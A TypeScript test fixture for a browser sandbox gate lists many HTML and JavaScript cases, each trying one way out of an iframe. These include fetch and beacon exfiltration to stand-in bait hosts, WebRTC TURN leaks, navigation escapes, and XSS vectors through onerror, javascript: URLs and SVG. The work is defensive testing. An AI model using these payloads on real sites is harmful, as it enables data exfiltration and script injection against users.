/*
Copyright 2026 Volt Data Lab

SPDX-License-Identifier: AGPL-3.0-only
Please see LICENSE in the repository root for full details.
*/

/**
 * Artifacts that each try one way of getting data out, or of getting at the app. The gate shows every one of
 * them through `usercontent/artifact/` and expects every bait to stay quiet. Each case tries exactly one way, and
 * names the one bait its control must reach, so that a control proves that way and no other.
 */

/** Where an attack aims. The host name carries the attack's id, so a DNS query or request names its source. */
export interface BaitAddresses {
    host: string;
    http: string;
    ws: string;
    stun: string;
    turn: string;
}

export type AttackCategory = "network" | "dns" | "navigation" | "app" | "webrtc" | "script";

/**
 * What the case's control must produce to prove its way out works in this browser:
 * - `http`: a request (or WebSocket upgrade) to the HTTP bait for this case's host name;
 * - `dns`: a lookup of this case's host name;
 * - `stun`: a STUN message on this case's own STUN port (see {@link stunPortFor});
 * - `execution`: a script in the artifact ran and said so, with this case's id;
 * - `message`: the artifact posted a message to the window that embeds it.
 */
export type Signal = "http" | "dns" | "stun" | "execution" | "message";

/**
 * What makes an `http` signal the case's own channel besides its host: the request's method and its `Upgrade`
 * header. A WebSocket handshake is a `GET` with `Upgrade: websocket`, a beacon, a ping and a form here are `POST`s,
 * and every other case's request is a plain `GET` (see {@link PLAIN_GET}).
 */
export interface HttpChannel {
    method: "GET" | "POST";
    upgrade: "" | "websocket";
}
export const PLAIN_GET: HttpChannel = { method: "GET", upgrade: "" };

/** The browsers whose results decide the gate; WebKit only has to hold its protected results. */
export type ControlBrowser = "chromium" | "firefox";

/**
 * How a browser shows, in the run itself, that it has no such channel, for a control that does not fire even
 * with the artifact as a page of its own:
 * - `console`: a console line of that page matching `pattern`;
 * - `probe`: `probe`, evaluated in that page, returns a string matching `pattern`;
 * - `preload`: Chromium's own reason for not prefetching this case's URL, read over CDP, matches `pattern`.
 * Only a declared diagnosis that shows up can make a cell inconclusive-but-justified; anything else is unproven.
 */
export interface Absence {
    kind: "console" | "probe" | "preload";
    /** Source tested against what the browser reported; kept as a string so the report can carry it. */
    pattern: string;
    /** For `probe`: a JavaScript expression that evaluates, possibly as a promise, to a string. */
    probe?: string;
    /** Why the browser has no such channel, for the report. */
    why: string;
}

export interface Attack {
    /** Unique, and the host name the case aims at (`<id>.bait.test`), so every record names its case. */
    id: string;
    category: AttackCategory;
    /** What the attack tries, for the report. */
    title: string;
    html: (bait: BaitAddresses) => string;
    /** Elements inside the artifact to click, as a user would, once it has loaded. All are `#id` selectors. */
    clicks?: string[];
    /**
     * Elements to point at and press the button on, then let go elsewhere: a hover and a press without a
     * click, which some engines take as a hint to resolve or connect. All are `#id` selectors.
     */
    presses?: string[];
    /**
     * The gestures' targets are made by a script, so they do not exist where scripts do not run: the protected
     * run shows they are absent instead of acting on them.
     */
    scriptMadeTargets?: boolean;
    /** The bait this case's control must reach; see {@link Signal}. */
    signal: Signal;
    /** For an `http` signal, the request that is the case's channel, if not a plain `GET`. */
    request?: HttpChannel;
    /** Declared diagnoses, by browser, for a channel the browser does not have. */
    absence?: Partial<Record<ControlBrowser, Absence>>;
    /**
     * For a `message` signal: what the case posts, as the gate records it (`JSON.stringify` of the data). Only
     * one of these, and not a message of another case, makes its control pass.
     */
    messages?: readonly string[];
}

const quote = (value: string): string => JSON.stringify(value);
const script = (source: string): string => `<script>${source}</script>`;
/** A script that runs in the body, for attacks that insert elements into it. */
const bodyScript = (source: string): string => `<body>${script(source)}`;
/** Markup for a nested `srcdoc`, written as a JS string literal. Splits `</script>` so it does not end the outer one. */
const nestedSource = (html: string): string => quote(html).replaceAll("</script>", "<\\/script>");

/** Open a peer connection to the STUN and TURN baits; the TURN user name is the data to get out. */
const rtcSource = (bait: BaitAddresses, id: string): string =>
    "const pc = new RTCPeerConnection({ iceServers: [" +
    `{ urls: ${quote(bait.stun)} }, { urls: ${quote(bait.turn)}, username: ${quote(`${id}-segredo`)}, credential: "x" }` +
    "] }); pc.createDataChannel('x'); pc.createOffer().then((offer) => pc.setLocalDescription(offer));";

const nestedRtc = (bait: BaitAddresses, id: string): string => `<!doctype html>${script(rtcSource(bait, id))}`;

/** Message an artifact's script posts to the app to show that it ran; the gate looks for it. */
export const EXECUTED_MARKER = "artifact-script-executed";

/**
 * What a script that manages to run does: tell the app, which cannot be stopped by any policy, and open a peer
 * connection, which no policy covers either. Single quotes only, so it fits in an attribute.
 */
const proofSource = (bait: BaitAddresses, id: string): string =>
    `try { top.postMessage({ marker: '${EXECUTED_MARKER}', id: '${id}' }, '*'); } catch (e) {}` +
    ` try { ${rtcSource(bait, id).replaceAll('"', "'")} } catch (e) {}`;

/** For an attribute value in double quotes. */
const attribute = (value: string): string => value.replaceAll("&", "&amp;").replaceAll('"', "&quot;");

/** For a `data:` URL. */
const dataUrl = (type: string, content: string): string => `data:${type},${encodeURIComponent(content)}`;

/**
 * Two frames with a refresh each, one to an ordinary page and one to `javascript:`: how often each loaded, and
 * whether the script ran. A refresh that works loads its frame a second time.
 */
const REFRESH_PROBE = `new Promise((resolve) => {
    const frame = (url) => {
        const element = document.createElement("iframe");
        element.loads = 0;
        element.addEventListener("load", () => element.loads++);
        element.srcdoc = '<meta http-equiv="refresh" content="0; url=' + url + '">';
        document.body.append(element);
        return element;
    };
    const plain = frame("about:blank");
    const script = frame("javascript:parent.refreshRan = true");
    setTimeout(() => resolve("plain=" + plain.loads + " javascript=" + script.loads + " ran=" + !!window.refreshRan), 2500);
})`;

export const ATTACKS: Attack[] = [
    // Requests the policy must block.
    {
        id: "fetch",
        category: "network",
        signal: "http",
        title: "fetch()",
        html: (b) => script(`fetch(${quote(`${b.http}/fetch?d=segredo`)}, { mode: "no-cors" }).catch(() => {});`),
    },
    {
        id: "xhr",
        category: "network",
        signal: "http",
        title: "XMLHttpRequest",
        html: (b) =>
            script(
                `const x = new XMLHttpRequest(); x.open("GET", ${quote(`${b.http}/xhr`)}); try { x.send(); } catch {}`,
            ),
    },
    {
        id: "websocket",
        category: "network",
        signal: "http",
        request: { method: "GET", upgrade: "websocket" },
        title: "WebSocket",
        html: (b) => script(`try { new WebSocket(${quote(`${b.ws}/ws`)}); } catch {}`),
    },
    {
        id: "eventsource",
        category: "network",
        signal: "http",
        title: "EventSource",
        html: (b) => script(`try { new EventSource(${quote(`${b.http}/sse`)}); } catch {}`),
    },
    {
        id: "beacon",
        category: "network",
        signal: "http",
        request: { method: "POST", upgrade: "" },
        title: "navigator.sendBeacon",
        html: (b) => script(`try { navigator.sendBeacon(${quote(`${b.http}/beacon`)}, "segredo"); } catch {}`),
    },
    {
        id: "img",
        category: "network",
        signal: "http",
        title: "<img src>",
        html: (b) => `<img src="${b.http}/img.png?d=segredo" alt="">`,
    },
    {
        id: "imgsrcset",
        category: "network",
        signal: "http",
        title: "<img srcset>",
        html: (b) => `<img srcset="${b.http}/srcset.png 1x, ${b.http}/srcset2.png 2x" alt="">`,
    },
    {
        id: "picture",
        category: "network",
        signal: "http",
        title: "<picture><source srcset>",
        html: (b) => `<picture><source srcset="${b.http}/picture.png"><img alt=""></picture>`,
    },
    {
        id: "inputimage",
        category: "network",
        signal: "http",
        title: "<input type=image src>",
        html: (b) => `<input type="image" src="${b.http}/input.png" alt="x">`,
    },
    {
        id: "svgimage",
        category: "network",
        signal: "http",
        title: "SVG <image href>",
        html: (b) => `<svg width="10" height="10"><image href="${b.http}/svg.png" width="10" height="10"/></svg>`,
    },
    {
        id: "svguse",
        category: "network",
        signal: "http",
        title: "SVG <use> with an external reference",
        html: (b) => `<svg width="10" height="10"><use href="${b.http}/sprite.svg#a"/></svg>`,
        absence: {
            chromium: {
                kind: "console",
                pattern: "Unsafe attempt to load URL http://svguse\\.bait\\.test:\\d+/sprite\\.svg",
                why: "SVG <use> refuses a document from another origin before requesting it",
            },
            firefox: {
                kind: "console",
                pattern: "may not load data from http://svguse\\.bait\\.test:\\d+/sprite\\.svg",
                why: "SVG <use> refuses a document from another origin before requesting it",
            },
        },
    },
    {
        id: "video",
        category: "network",
        signal: "http",
        title: "<video src>",
        html: (b) => `<video src="${b.http}/v.mp4" autoplay muted preload="auto"></video>`,
    },
    {
        id: "videoposter",
        category: "network",
        signal: "http",
        title: "<video poster>",
        html: (b) => `<video poster="${b.http}/poster.png" width="10" height="10"></video>`,
    },
    {
        id: "audio",
        category: "network",
        signal: "http",
        title: "<audio src>",
        html: (b) => `<audio src="${b.http}/a.mp3" preload="auto" autoplay muted></audio>`,
    },
    {
        id: "stylesheet",
        category: "network",
        signal: "http",
        title: '<link rel="stylesheet">',
        html: (b) => `<link rel="stylesheet" href="${b.http}/style.css">`,
    },
    {
        id: "cssurlstyle",
        category: "network",
        signal: "http",
        title: "CSS url() in a <style>",
        html: (b) => `<style>body { background: url("${b.http}/bg.png"); }</style><p>x</p>`,
    },
    {
        id: "cssurlattr",
        category: "network",
        signal: "http",
        title: "CSS url() in a style attribute",
        html: (b) => `<div style="width: 10px; height: 10px; background-image: url('${b.http}/inline.png')"></div>`,
    },
    {
        id: "cssimageset",
        category: "network",
        signal: "http",
        title: "CSS image-set()",
        html: (b) =>
            `<div style="width: 10px; height: 10px; background-image: image-set(url('${b.http}/set.png') 1x)"></div>`,
    },
    {
        id: "cssimport",
        category: "network",
        signal: "http",
        title: "CSS @import",
        html: (b) => `<style>@import url("${b.http}/import.css");</style>`,
    },
    {
        id: "cssimportescape",
        category: "network",
        signal: "http",
        title: "CSS @import written with an escape (@\\69mport)",
        html: (b) => `<style>@\\69mport url("${b.http}/escaped.css");</style>`,
    },
    {
        id: "fontface",
        category: "network",
        signal: "http",
        title: "CSS @font-face",
        html: (b) =>
            `<style>@font-face { font-family: isca; src: url("${b.http}/font.woff2"); } p { font-family: isca; }</style><p>texto</p>`,
    },
    {
        id: "bodybackground",
        category: "network",
        signal: "http",
        title: "<body background>",
        html: (b) => `<body background="${b.http}/body.png"><p>x</p>`,
    },
    {
        id: "scriptsrc",
        category: "network",
        signal: "http",
        title: "<script src>",
        html: (b) => `<script src="${b.http}/script.js"></script>`,
    },
    {
        id: "prefetch",
        category: "network",
        signal: "http",
        title: '<link rel="prefetch">',
        html: (b) => `<link rel="prefetch" href="${b.http}/prefetch">`,
    },
    {
        id: "preload",
        category: "network",
        signal: "http",
        title: '<link rel="preload">',
        html: (b) => `<link rel="preload" as="fetch" href="${b.http}/preload" crossorigin>`,
    },
    {
        id: "speculation",
        category: "network",
        signal: "http",
        title: "speculation rules",
        html: (b) =>
            `<script type="speculationrules">${JSON.stringify({ prefetch: [{ source: "list", urls: [`${b.http}/speculation`] }] })}</script>`,
        absence: {
            chromium: {
                kind: "preload",
                pattern: "^PrefetchNotEligibleSchemeIsNotHttps$",
                why:
                    "Chromium does not prefetch over plain HTTP, which is what the gate's baits speak; it says so " +
                    "over its Preload protocol. (In the artifact's frame, an inline rule set is a script, which " +
                    "script-src 'none' refuses anyway.)",
            },
            firefox: {
                kind: "probe",
                probe: 'String(typeof HTMLScriptElement.supports === "function" && HTMLScriptElement.supports("speculationrules"))',
                pattern: "^false$",
                why: "Firefox does not support speculation rules",
            },
        },
    },
    {
        id: "worker",
        category: "network",
        signal: "http",
        title: "Worker from a blob",
        html: (b) =>
            script(
                `try { new Worker(URL.createObjectURL(new Blob([${quote(`fetch("${b.http}/worker")`)}], { type: "text/javascript" }))); } catch {}`,
            ),
    },
    {
        id: "aping",
        category: "network",
        signal: "http",
        request: { method: "POST", upgrade: "" },
        title: "<a ping>, clicked",
        clicks: ["#ping"],
        html: (b) => `<a id="ping" href="#alvo" ping="${b.http}/ping">clique</a><p id="alvo">alvo</p>`,
    },

    // Name resolution and connections without a request.
    {
        id: "dnsprefetch",
        category: "dns",
        signal: "dns",
        title: '<link rel="dns-prefetch">',
        html: (b) => `<link rel="dns-prefetch" href="//${b.host}">`,
    },
    {
        id: "preconnect",
        category: "dns",
        signal: "dns",
        title: '<link rel="preconnect">',
        html: (b) => `<link rel="preconnect" href="${b.http}">`,
    },
    {
        id: "dnsprefetchscript",
        category: "dns",
        signal: "dns",
        title: "dns-prefetch <link> added by script",
        html: (b) =>
            script(
                `const l = document.createElement("link"); l.rel = "dns-prefetch"; l.href = ${quote(`//${b.host}`)}; document.head.append(l);`,
            ),
    },
    {
        id: "preconnectscript",
        category: "dns",
        signal: "dns",
        title: "preconnect <link> added by script",
        html: (b) =>
            script(
                `const l = document.createElement("link"); l.rel = "preconnect"; l.href = ${quote(b.http)}; document.head.append(l);`,
            ),
    },
    {
        id: "dnsrel",
        category: "dns",
        signal: "dns",
        title: "<link> turned into preconnect after insertion",
        html: (b) =>
            script(
                `const l = document.createElement("link"); l.href = ${quote(b.http)}; document.head.append(l); setTimeout(() => { l.rel = "preconnect"; document.head.append(l); }, 50);`,
            ),
    },
    {
        id: "dnscontrolonlink",
        category: "dns",
        signal: "dns",
        title: "x-dns-prefetch-control turned back on, then dns-prefetch",
        html: (b) =>
            `<meta http-equiv="x-dns-prefetch-control" content="on"><link rel="dns-prefetch" href="//${b.host}">`,
    },
    {
        id: "dnscontrolonanchor",
        category: "dns",
        signal: "dns",
        title: "x-dns-prefetch-control turned back on, then a link, hovered and pressed",
        presses: ["#a"],
        html: (b) => `<meta http-equiv="x-dns-prefetch-control" content="on"><a id="a" href="${b.http}/a">a</a>`,
    },
    {
        id: "anchorhttp",
        category: "dns",
        signal: "dns",
        title: "link, hovered and pressed, never clicked",
        presses: ["#a"],
        html: (b) => `<a id="a" href="${b.http}/one">one</a>`,
    },
    {
        id: "anchorschemeless",
        category: "dns",
        signal: "dns",
        title: "scheme-relative link, hovered and pressed, never clicked",
        presses: ["#a"],
        html: (b) => `<a id="a" href="//${b.host}/two">two</a>`,
    },
    {
        id: "anchorsvg",
        category: "dns",
        signal: "dns",
        title: "SVG link, hovered and pressed, never clicked",
        presses: ["#a"],
        html: (b) =>
            `<svg width="80" height="30"><a id="a" href="${b.http}/svg"><text y="20" font-size="20">svg</text></a></svg>`,
    },
    {
        id: "anchorscript",
        category: "dns",
        signal: "dns",
        title: "link added by script, hovered and pressed, never clicked",
        presses: ["#a"],
        scriptMadeTargets: true,
        html: (b) =>
            bodyScript(
                `const a = document.createElement("a"); a.id = "a"; a.href = ${quote(`${b.http}/three`)}; a.textContent = "three"; document.body.append(a);`,
            ),
    },
    {
        id: "hoverlate",
        category: "dns",
        signal: "http",
        title: "link whose href is set after insertion, clicked",
        clicks: ["#late"],
        html: (b) =>
            `<a id="late">late</a>` +
            bodyScript(`setTimeout(() => { document.getElementById("late").href = ${quote(`${b.http}/late`)}; }, 50);`),
    },
    {
        id: "hoversvg",
        category: "dns",
        signal: "http",
        title: "SVG link, clicked",
        clicks: ["#svg"],
        html: (b) =>
            `<svg width="40" height="20"><a id="svg" href="${b.http}/svg-click"><text y="15">svg</text></a></svg>`,
    },

    // Leaving the frame.
    {
        id: "location",
        category: "navigation",
        signal: "http",
        title: "location = …",
        html: (b) => script(`setTimeout(() => { location.href = ${quote(`${b.http}/location`)}; }, 50);`),
    },
    {
        id: "metarefresh",
        category: "navigation",
        signal: "http",
        title: "<meta http-equiv=refresh>",
        html: (b) => `<meta http-equiv="refresh" content="0; url=${b.http}/refresh">`,
    },
    {
        id: "refreshscript",
        category: "navigation",
        signal: "http",
        title: "<meta http-equiv=refresh> inserted by script",
        html: (b) =>
            script(
                `const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = ${quote(`0; url=${b.http}/refresh-script`)}; document.head.append(m);`,
            ),
    },
    {
        id: "formsubmit",
        category: "navigation",
        signal: "http",
        request: { method: "POST", upgrade: "" },
        title: "<form> submit()",
        html: (b) =>
            `<form id="f" method="post" action="${b.http}/form"><input name="d" value="segredo"></form>` +
            script(`try { document.getElementById("f").submit(); } catch {}`),
    },
    {
        id: "formrequestsubmit",
        category: "navigation",
        signal: "http",
        request: { method: "POST", upgrade: "" },
        title: "<form> requestSubmit()",
        html: (b) =>
            `<form id="f" method="post" action="${b.http}/form2"><input name="d" value="segredo"></form>` +
            script(`try { document.getElementById("f").requestSubmit(); } catch {}`),
    },
    {
        id: "formclick",
        category: "navigation",
        signal: "http",
        request: { method: "POST", upgrade: "" },
        title: "<form>, submit button clicked",
        clicks: ["#send"],
        html: (b) =>
            `<form method="post" action="${b.http}/form3"><input name="d" value="segredo"><button id="send">enviar</button></form>`,
    },
    {
        id: "windowopen",
        category: "navigation",
        signal: "http",
        title: "window.open",
        html: (b) => script(`try { window.open(${quote(`${b.http}/open`)}); } catch {}`),
    },
    {
        id: "topnav",
        category: "navigation",
        signal: "http",
        title: "top.location",
        html: (b) => script(`try { top.location = ${quote(`${b.http}/top`)}; } catch {}`),
    },
    {
        id: "parentnav",
        category: "navigation",
        signal: "http",
        title: "parent.location",
        html: (b) => script(`try { parent.location = ${quote(`${b.http}/parent`)}; } catch {}`),
    },
    {
        id: "linkself",
        category: "navigation",
        signal: "http",
        title: "link clicked",
        clicks: ["#l"],
        html: (b) => `<a id="l" href="${b.http}/self">self</a>`,
    },
    {
        id: "linkblank",
        category: "navigation",
        signal: "http",
        title: "target=_blank link clicked",
        clicks: ["#l"],
        html: (b) => `<a id="l" target="_blank" href="${b.http}/blank">blank</a>`,
    },
    {
        id: "linktop",
        category: "navigation",
        signal: "http",
        title: "target=_top link clicked",
        clicks: ["#l"],
        html: (b) => `<a id="l" target="_top" href="${b.http}/top-link">top</a>`,
    },
    {
        id: "base",
        category: "navigation",
        signal: "http",
        title: "<base href> with a relative image",
        html: (b) => `<base href="${b.http}/base/"><img src="x.png" alt="">`,
    },
    {
        id: "framestatic",
        category: "navigation",
        signal: "http",
        title: "<iframe src> in the markup",
        html: (b) => `<iframe src="${b.http}/frame-static"></iframe>`,
    },
    {
        id: "framedynamic",
        category: "navigation",
        signal: "http",
        title: "<iframe src> inserted by script",
        html: (b) =>
            bodyScript(
                `const f = document.createElement("iframe"); f.src = ${quote(`${b.http}/frame-dynamic`)}; document.body.append(f);`,
            ),
    },
    {
        id: "framesrcdocfetch",
        category: "navigation",
        signal: "http",
        title: "nested srcdoc frame that fetches",
        html: (b) =>
            bodyScript(
                `const g = document.createElement("iframe"); g.srcdoc = ${nestedSource(script(`fetch(${quote(`${b.http}/nested-fetch`)}, { mode: "no-cors" }).catch(() => {})`))}; document.body.append(g);`,
            ),
    },

    // Talking to the app.
    {
        id: "postmessage",
        category: "app",
        signal: "message",
        title: "postMessage to the parent and the app",
        messages: [
            JSON.stringify({ type: "ready" }),
            JSON.stringify({ type: "loaded" }),
            JSON.stringify("!clawdia aprovar"),
        ],
        html: () =>
            script(
                `parent.postMessage({ type: "ready" }, "*");` +
                    `top.postMessage({ type: "ready" }, "*");` +
                    `top.postMessage({ type: "loaded" }, "*");` +
                    `const c = new MessageChannel(); top.postMessage({ type: "ready" }, "*", [c.port2]);` +
                    `top.postMessage("!clawdia aprovar", "*");`,
            ),
    },

    // WebRTC, which the policy does not cover.
    {
        id: "rtcdirect",
        category: "webrtc",
        signal: "stun",
        title: "RTCPeerConnection with STUN and TURN",
        html: (b) => script(`try { ${rtcSource(b, "rtcdirect")} } catch {}`),
    },
    {
        id: "rtcsrcdoc",
        category: "webrtc",
        signal: "stun",
        title: "RTCPeerConnection from a nested srcdoc frame",
        html: (b) =>
            bodyScript(
                `const f = document.createElement("iframe"); f.srcdoc = ${nestedSource(nestedRtc(b, "rtcsrcdoc"))}; document.body.appendChild(f);`,
            ),
    },
    {
        id: "rtcinnerhtml",
        category: "webrtc",
        signal: "stun",
        title: "nested srcdoc frame via innerHTML",
        html: (b) =>
            `<div id="d"></div>` +
            script(
                `document.getElementById("d").innerHTML = ${nestedSource(`<iframe srcdoc="${nestedRtc(b, "rtcinnerhtml").replaceAll('"', "&quot;")}"></iframe>`)};`,
            ),
    },
    {
        id: "rtcstatic",
        category: "webrtc",
        signal: "stun",
        title: "nested srcdoc frame in the markup",
        html: (b) => `<iframe srcdoc="${nestedRtc(b, "rtcstatic").replaceAll('"', "&quot;")}"></iframe>`,
    },
    {
        id: "rtcjsurl",
        category: "webrtc",
        signal: "stun",
        title: "nested frame with a javascript: URL",
        html: (b) =>
            bodyScript(
                `const f = document.createElement("iframe"); f.src = ${nestedSource(`javascript:${quote(nestedRtc(b, "rtcjsurl"))}`)}; document.body.appendChild(f);`,
            ),
    },
    {
        id: "rtcshadow",
        category: "webrtc",
        signal: "stun",
        title: "nested frame inside a shadow root",
        html: (b) =>
            bodyScript(
                `const root = document.body.attachShadow({ mode: "closed" }); const f = document.createElement("iframe"); f.srcdoc = ${nestedSource(nestedRtc(b, "rtcshadow"))}; root.appendChild(f);`,
            ),
    },
    {
        id: "rtcdsd",
        category: "webrtc",
        signal: "stun",
        title: "nested frame inside a declarative shadow root",
        html: (b) =>
            `<div><template shadowrootmode="closed"><iframe srcdoc="${nestedRtc(b, "rtcdsd").replaceAll('"', "&quot;")}"></iframe></template></div>`,
    },
    {
        id: "rtcwrite",
        category: "webrtc",
        signal: "stun",
        title: "nested frame through document.write",
        html: (b) =>
            script(
                `window.addEventListener("load", () => { try { document.write(${nestedSource(`<iframe srcdoc="${nestedRtc(b, "rtcwrite").replaceAll('"', "&quot;")}"></iframe>`)}); } catch {} });`,
            ),
    },
    {
        id: "rtcbusy",
        category: "webrtc",
        signal: "stun",
        title: "nested srcdoc frame, then a busy loop",
        html: (b) =>
            bodyScript(
                `const f = document.createElement("iframe"); f.srcdoc = ${nestedSource(nestedRtc(b, "rtcbusy"))}; document.body.appendChild(f);` +
                    "const end = Date.now() + 1500; while (Date.now() < end) {}",
            ),
    },
];

/**
 * Every way I know for markup alone to start a script. Without scripts, none of them may run; each control shows
 * the proof works where scripts are allowed.
 */
const scriptAttacks: Omit<Attack, "category" | "signal">[] = [
    {
        id: "xscript",
        title: "inline <script>",
        html: (b) => script(proofSource(b, "xscript")),
    },
    {
        id: "xscriptsrc",
        title: "<script src> with a data: URL",
        html: (b) => `<script src="${attribute(dataUrl("text/javascript", proofSource(b, "xscriptsrc")))}"></script>`,
    },
    {
        id: "xbodyonload",
        title: "<body onload>",
        html: (b) => `<body onload="${attribute(proofSource(b, "xbodyonload"))}"><p>corpo</p>`,
    },
    {
        id: "ximgonerror",
        title: "<img onerror>",
        html: (b) =>
            `<img src="data:image/png;base64,AAAA" alt="" onerror="${attribute(proofSource(b, "ximgonerror"))}">`,
    },
    {
        id: "xautofocus",
        title: "<input autofocus onfocus>",
        html: (b) => `<input autofocus onfocus="${attribute(proofSource(b, "xautofocus"))}">`,
    },
    {
        id: "xtoggle",
        title: "<details open ontoggle>",
        html: (b) => `<details open ontoggle="${attribute(proofSource(b, "xtoggle"))}"><summary>s</summary>d</details>`,
    },
    {
        id: "xstyleonload",
        title: "<style onload>",
        html: (b) =>
            `<style onload="${attribute(proofSource(b, "xstyleonload"))}">p { color: var(--ea-texto); }</style>`,
    },
    {
        id: "xvideoerror",
        title: "<video onerror>",
        html: (b) =>
            `<video src="data:video/mp4;base64,AAAA" onerror="${attribute(proofSource(b, "xvideoerror"))}"></video>`,
    },
    {
        id: "xsourceerror",
        title: "<source onerror>",
        html: (b) =>
            `<video><source src="data:video/mp4;base64,AAAA" onerror="${attribute(proofSource(b, "xsourceerror"))}"></video>`,
    },
    {
        id: "xsvgonload",
        title: "SVG onload",
        html: (b) => `<svg width="10" height="10" onload="${attribute(proofSource(b, "xsvgonload"))}"></svg>`,
    },
    {
        id: "xsvgscript",
        title: "SVG <script>",
        html: (b) => `<svg width="10" height="10"><script>${proofSource(b, "xsvgscript")}</script></svg>`,
    },
    {
        id: "xsvgset",
        // `<animate>` does not apply to `href` in any engine; `<set>` does, `javascript:` included.
        title: "SVG <set> turning a link into javascript:, clicked",
        clicks: ["#set-target"],
        html: (b) =>
            `<svg width="80" height="40"><a id="set-link"><set attributeName="href" to="${attribute(`javascript:${proofSource(b, "xsvgset")}`)}" begin="0s" fill="freeze"/>` +
            `<rect id="set-target" width="80" height="40" fill="currentColor"/></a></svg>`,
    },
    {
        id: "xjslink",
        title: "javascript: link, clicked",
        clicks: ["#js"],
        html: (b) => `<a id="js" href="${attribute(`javascript:${proofSource(b, "xjslink")}`)}">clique</a>`,
    },
    {
        id: "xformaction",
        title: "javascript: form action, submitted",
        clicks: ["#send"],
        html: (b) =>
            `<form action="${attribute(`javascript:${proofSource(b, "xformaction")}`)}"><button id="send">enviar</button></form>`,
    },
    {
        id: "xformformaction",
        title: "javascript: formaction, submitted",
        clicks: ["#send"],
        html: (b) =>
            `<form><button id="send" formaction="${attribute(`javascript:${proofSource(b, "xformformaction")}`)}">enviar</button></form>`,
    },
    {
        id: "xjsframe",
        title: "<iframe src=javascript:>",
        html: (b) =>
            `<iframe src="${attribute(`javascript:'${script(proofSource(b, "xjsframe")).replaceAll("'", "\\'")}'`)}"></iframe>`,
    },
    {
        id: "xsrcdoc",
        title: "nested <iframe srcdoc> with a script",
        html: (b) => `<iframe srcdoc="${attribute(script(proofSource(b, "xsrcdoc")))}"></iframe>`,
    },
    {
        id: "xobjecthtml",
        title: "<object> with an HTML data: URL",
        html: (b) =>
            `<object data="${attribute(dataUrl("text/html", script(proofSource(b, "xobjecthtml"))))}"></object>`,
    },
    {
        id: "xembedsvg",
        title: "<embed> with an SVG data: URL",
        html: (b) =>
            `<embed src="${attribute(dataUrl("image/svg+xml", `<svg xmlns="http://www.w3.org/2000/svg" onload="${attribute(proofSource(b, "xembedsvg"))}"/>`))}">`,
    },
    {
        id: "xmetajs",
        title: "<meta http-equiv=refresh> to javascript:",
        html: (b) =>
            `<meta http-equiv="refresh" content="${attribute(`0; url=javascript:${proofSource(b, "xmetajs")}`)}">`,
        absence: {
            chromium: {
                kind: "probe",
                probe: REFRESH_PROBE,
                pattern: "^plain=2 javascript=1 ran=false$",
                why: "a refresh to an ordinary URL navigates, the same refresh to javascript: is refused",
            },
            firefox: {
                kind: "probe",
                probe: REFRESH_PROBE,
                pattern: "^plain=2 javascript=1 ran=false$",
                why: "a refresh to an ordinary URL navigates, the same refresh to javascript: is refused",
            },
        },
    },
    {
        id: "xshadow",
        title: "declarative shadow root with an onerror image",
        html: (b) =>
            `<div><template shadowrootmode="open"><img src="data:image/png;base64,AAAA" alt="" onerror="${attribute(proofSource(b, "xshadow"))}"></template></div>`,
    },
];

export const SCRIPT_ATTACKS: Attack[] = scriptAttacks.map((attack) => ({
    ...attack,
    category: "script",
    signal: "execution",
}));

/** An in-page link the artifact may use; it must stay in the page, with no request and no error page. */
export const IN_PAGE_LINK_HTML =
    '<style>#fim:target { color: rgb(1, 2, 3); }</style><a id="go" href="#fim">ir ao fim</a>' +
    '<div style="height: 2000px"></div><p id="fim">fim</p>';

/** An artifact that never yields; the app must stay usable and its panel closable. */
export const INFINITE_LOOP_HTML = "<p>laço</p><script>while (true) {}</script>";

/** The behaviour checks, which have no way out to control. */
export const FUNCTIONAL_CASES = [
    // Records the app's timers as `heartbeats`.
    { id: "loop", title: "loop: an artifact that never yields leaves the app usable", heartbeats: true },
    { id: "inpage", title: "in-page link: following it stays in the artifact" },
    { id: "engine", title: "engine: artifacts open only where the gate has proved them" },
];

/** Every case that is a way out, in a fixed order. */
export const ALL_ATTACKS: Attack[] = [...ATTACKS, ...SCRIPT_ATTACKS];

/** The first of the STUN ports, one per case, so that a STUN message names the case that sent it. */
export const STUN_PORT_BASE = 40000;

/** This case's own STUN port. */
export function stunPortFor(id: string): number {
    const index = ALL_ATTACKS.findIndex((attack) => attack.id === id);
    if (index < 0) throw new Error(`No STUN port for ${id}: not a case`);
    return STUN_PORT_BASE + index;
}
